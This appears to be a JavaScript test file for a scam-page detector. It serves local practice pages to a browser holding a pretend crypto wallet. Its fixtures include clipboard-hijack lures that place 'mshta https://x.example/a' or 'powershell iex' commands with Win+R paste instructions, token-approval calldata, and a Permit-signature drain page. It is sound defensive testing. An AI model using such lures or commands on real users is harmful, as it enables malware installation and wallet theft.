// Checks the pretend wallet and clipboard on small local pages. No real wallet, no real site.
import assert from 'node:assert/strict';
import { createServer } from 'node:http';
import { clickFirst } from './clicker.js';
import { explain, withTraps } from './look.js';
import { makePC } from './pc.js';
import { PAGES } from './practice/pages.js';
import { readTraps, wantsSecretWords } from './traps.js';
import { needChrome } from './chrome.js';
needChrome('traps');
const bad = (e, t) => readTraps([e], t).some(x => x.bad),
  one = '0'.repeat(63) + '1',
  any = 'f'.repeat(64),
  A = '0'.repeat(64);
for (const [d, v, want] of [
  ['0x095ea7b3' + A + any, 0, true],
  ['0x095ea7b3' + A + A, 0, false],
  ['0xa22cb465' + A + one, 0, true],
  ['0xa22cb465' + A + A, 0, false],
  ['0xa9059cbb' + A + one, 0, true],
  ['0x', '0x10', true],
  ['0x', 0, false],
  ['0xd0e30db0', 0, true],
  ['junk', 'junk', true]
])
  assert.equal(bad({ kind: 'send', v: [{ data: d, value: v }] }), want, d.slice(0, 10));
assert(bad({ kind: 'typed', v: 'PermitBatch' }));
assert(!bad({ kind: 'typed', v: 'Mail' }));
assert(!bad({ kind: 'sign' }));
assert(!bad({ kind: 'connect' }));
readTraps([{ kind: 'send', v: 5 }, { kind: 'typed' }, { kind: 'copy' }, { kind: 'x' }]);
const steps = 'Press Windows + R then Ctrl + V';
assert(bad({ kind: 'copy', v: 'powershell -w hidden x' }, steps));
assert(!bad({ kind: 'copy', v: 'hello there' }, steps));
assert(
  !bad({ kind: 'copy', v: 'curl -L https://fly.io/install.sh | sh' }, 'Install our tool'),
  'a normal install page is not called bad'
);
assert(wantsSecretWords({ text: 'Enter your 12-word recovery phrase', fields: [{}] }));
assert(!wantsSecretWords({ text: 'Never share your recovery phrase', fields: [] }));
assert.equal(withTraps({ verdict: 'nothing', why: 'w', traps: [{ text: 't', bad: true }] }).verdict, 'bad');
assert.equal(withTraps({ verdict: 'bad', why: 'w', traps: [{ text: 't', bad: false }] }).verdict, 'bad');
const W = (id, js) =>
  `<button id=b style="position:absolute;left:0;top:0;width:200px;height:100px">Connect wallet</button><title>${id}</title><script>b.onclick=async()=>{try{${js}}catch(e){document.title='refused '+e.code}}</script>`;
const own = {
  '/permit': W(
    'p',
    "let w;addEventListener('eip6963:announceProvider',e=>w=e.detail.provider);dispatchEvent(new Event('eip6963:requestProvider'));const [a]=await w.request({method:'eth_requestAccounts'});await w.request({method:'eth_signTypedData_v4',params:[a,JSON.stringify({primaryType:'Permit'})]})"
  ),
  '/oldcopy': `<button id=b style="position:absolute;left:0;top:0;width:200px;height:100px">OK</button><p>Press Win + R, paste it</p><textarea id=t>mshta https://x.example/a</textarea><script>b.onclick=()=>{t.select();document.execCommand('copy')}</script>`,
  '/flag':
    '<script>document.title=String(ethereum.isPretend)+Object.keys(window).filter(k=>/^w[0-9a-f]{32}$/.test(k)).length</script>',
  '/load': '<script>navigator.clipboard.writeText("powershell iex x")</script>To continue, press Windows key + R'
};
const site = createServer((q, r) => {
  q.resume();
  const p = own[q.url] || PAGES[q.url];
  r.writeHead(p ? 200 : 404, { 'content-type': 'text/html; charset=utf-8' });
  r.end(p || '');
});
await new Promise(r => site.listen(0, '127.0.0.1', r));
const base = `http://127.0.0.1:${site.address().port}`,
  pc = makePC(),
  brain = { look: async () => ({ says_it_is: 'x', address_fits: 'yes', story: 's' }), owner: async () => null };
const look = async (p, tap) => {
  const o = await pc.open(base + p, true);
  if (tap) await pc.tap(50, 50);
  return explain(base + p, () => {}, pc, { brain }, o);
};
try {
  const coins = await clickFirst(base + '/practice/coins', () => {}, pc, { pace: 50 });
  assert.equal(coins.verdict, 'bad');
  assert.match(coins.traps.map(t => t.text).join(' '), /take all of one kind/);
  const robot = await clickFirst(base + '/practice/robot', () => {}, pc, { pace: 50 });
  assert.equal(robot.verdict, 'bad');
  assert.match(robot.traps[0].text, /secretly copied a command/);
  const parcel = await clickFirst(base + '/practice/parcel', () => {}, pc, { pace: 50 });
  assert.equal(parcel.verdict, 'bad', 'the parcel is caught even without the AI');
  assert(parcel.asked.includes('card'));
  assert.equal((await clickFirst(base + '/practice/bus-times', () => {}, pc, { pace: 50 })).verdict, 'nothing');
  const p = await look('/permit', true);
  assert.equal(p.verdict, 'bad');
  assert.match(p.why, /signature that lets it take/);
  assert.equal((await pc.look()).title, 'refused 4001', 'the wallet always says no');
  assert.equal((await look('/oldcopy', true)).verdict, 'bad');
  assert.equal((await look('/load')).verdict, 'bad', 'caught without a tap');
  await look('/flag');
  assert.equal((await pc.look()).title, 'undefined0', 'real pages are not told the wallet is pretend');
  console.log('trap checks passed');
} finally {
  await pc.close();
  site.close();
}
